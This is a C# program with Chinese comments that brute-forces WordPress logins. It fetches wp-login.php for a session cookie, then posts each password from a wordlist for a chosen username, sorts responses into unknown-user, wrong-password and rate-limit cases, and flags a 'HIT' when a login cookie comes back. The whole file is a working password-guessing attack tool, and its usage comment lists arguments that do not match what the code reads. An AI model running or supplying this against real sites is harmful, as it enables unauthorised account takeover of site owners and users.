using System;
using System.Collections.Generic;
using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Text.RegularExpressions;

class Login
{
    // 用法: Login <host> <port> <userFile> <reqOutPrefix> <outDir>
    // 带 cookie 会话的 wp-login.php 爆破：先 GET 取 testcookie，再 POST 登录
    static string host;
    static int port;

    static void Main(string[] args)
    {
        host = args[0];
        port = int.Parse(args[1]);
        string user = args[2];
        string passFile = args[3];
        string outDir = args[4];
        if (!Directory.Exists(outDir)) Directory.CreateDirectory(outDir);

        string[] passes = File.ReadAllLines(passFile);
        int idx = 0;
        foreach (string raw in passes)
        {
            string pw = raw.Trim();
            if (pw.Length == 0) continue;
            idx++;
            Dictionary<string, string> jar = new Dictionary<string, string>();
            try
            {
                // 1) GET 登录页拿 cookie
                string getReq = "GET /wp-login.php HTTP/1.1\r\nHost: " + host + ":" + port + "\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\nConnection: close\r\n\r\n";
                File.WriteAllText(Path.Combine(outDir, "g" + idx + ".req"), getReq);
                byte[] gresp = Send(getReq);
                File.WriteAllBytes(Path.Combine(outDir, "g" + idx + ".bin"), gresp);
                ParseCookies(gresp, jar);

                // 2) POST 登录
                string body = "log=" + Uri.EscapeDataString(user) + "&pwd=" + Uri.EscapeDataString(pw)
                    + "&wp-submit=Log+In&redirect_to=" + Uri.EscapeDataString("/wp-admin/") + "&testcookie=1";
                StringBuilder sb = new StringBuilder();
                sb.Append("POST /wp-login.php HTTP/1.1\r\n");
                sb.Append("Host: " + host + ":" + port + "\r\n");
                sb.Append("User-Agent: Mozilla/5.0\r\n");
                sb.Append("Content-Type: application/x-www-form-urlencoded\r\n");
                sb.Append("Content-Length: " + Encoding.UTF8.GetByteCount(body) + "\r\n");
                sb.Append("Cookie: " + CookieHeader(jar) + "\r\n");
                sb.Append("Connection: close\r\n\r\n");
                sb.Append(body);
                string postReq = sb.ToString();
                File.WriteAllText(Path.Combine(outDir, "p" + idx + ".req"), postReq);
                byte[] presp = Send(postReq);
                File.WriteAllBytes(Path.Combine(outDir, "p" + idx + ".bin"), presp);

                string head = Encoding.UTF8.GetString(presp, 0, Math.Min(presp.Length, 4000));
                string status = head.Split('\n')[0].Trim();
                bool loggedIn = head.IndexOf("wordpress_logged_in", StringComparison.OrdinalIgnoreCase) >= 0;
                int loc = head.IndexOf("Location:", StringComparison.OrdinalIgnoreCase);
                string location = "";
                if (loc >= 0)
                {
                    int e = head.IndexOf("\r\n", loc);
                    location = head.Substring(loc, e - loc).Trim();
                }
                string err = "";
                if (head.IndexOf("Unknown username", StringComparison.OrdinalIgnoreCase) >= 0) err = "NOUSER";
                else if (head.IndexOf("incorrect", StringComparison.OrdinalIgnoreCase) >= 0) err = "BADPWD";
                else if (head.IndexOf("Cookies are blocked", StringComparison.OrdinalIgnoreCase) >= 0) err = "COOKIEBLOCK";
                else if (head.IndexOf("Too many", StringComparison.OrdinalIgnoreCase) >= 0) err = "RATELIMIT";
                Console.WriteLine(pw + "\t" + status + "\t" + location + "\t" + err + "\tloggedin=" + loggedIn);
                if (loggedIn) { Console.WriteLine("HIT: " + pw); }
            }
            catch (Exception ex)
            {
                Console.WriteLine(pw + "\tERR " + ex.GetType().Name);
            }
        }
    }

    static byte[] Send(string req)
    {
        byte[] b = Encoding.UTF8.GetBytes(req);
        using (TcpClient c = new TcpClient())
        {
            c.Connect(host, port);
            using (NetworkStream s = c.GetStream())
            {
                s.ReadTimeout = 25000;
                s.Write(b, 0, b.Length);
                s.Flush();
                MemoryStream ms = new MemoryStream();
                byte[] buf = new byte[16384];
                while (true)
                {
                    int n;
                    try { n = s.Read(buf, 0, buf.Length); } catch { break; }
                    if (n <= 0) break;
                    ms.Write(buf, 0, n);
                }
                return ms.ToArray();
            }
        }
    }

    static void ParseCookies(byte[] resp, Dictionary<string, string> jar)
    {
        string head = Encoding.UTF8.GetString(resp, 0, Math.Min(resp.Length, 8000));
        int hdrEnd = head.IndexOf("\r\n\r\n");
        if (hdrEnd > 0) head = head.Substring(0, hdrEnd);
        foreach (string line in head.Split(new string[] { "\r\n" }, StringSplitOptions.None))
        {
            if (line.StartsWith("Set-Cookie:", StringComparison.OrdinalIgnoreCase))
            {
                string v = line.Substring(11).Trim();
                int semi = v.IndexOf(';');
                string kv = semi >= 0 ? v.Substring(0, semi) : v;
                int eq = kv.IndexOf('=');
                if (eq > 0) jar[kv.Substring(0, eq).Trim()] = kv.Substring(eq + 1).Trim();
            }
        }
    }

    static string CookieHeader(Dictionary<string, string> jar)
    {
        StringBuilder sb = new StringBuilder();
        foreach (KeyValuePair<string, string> kv in jar)
        {
            if (sb.Length > 0) sb.Append("; ");
            sb.Append(kv.Key).Append("=").Append(kv.Value);
        }
        return sb.ToString();
    }
}
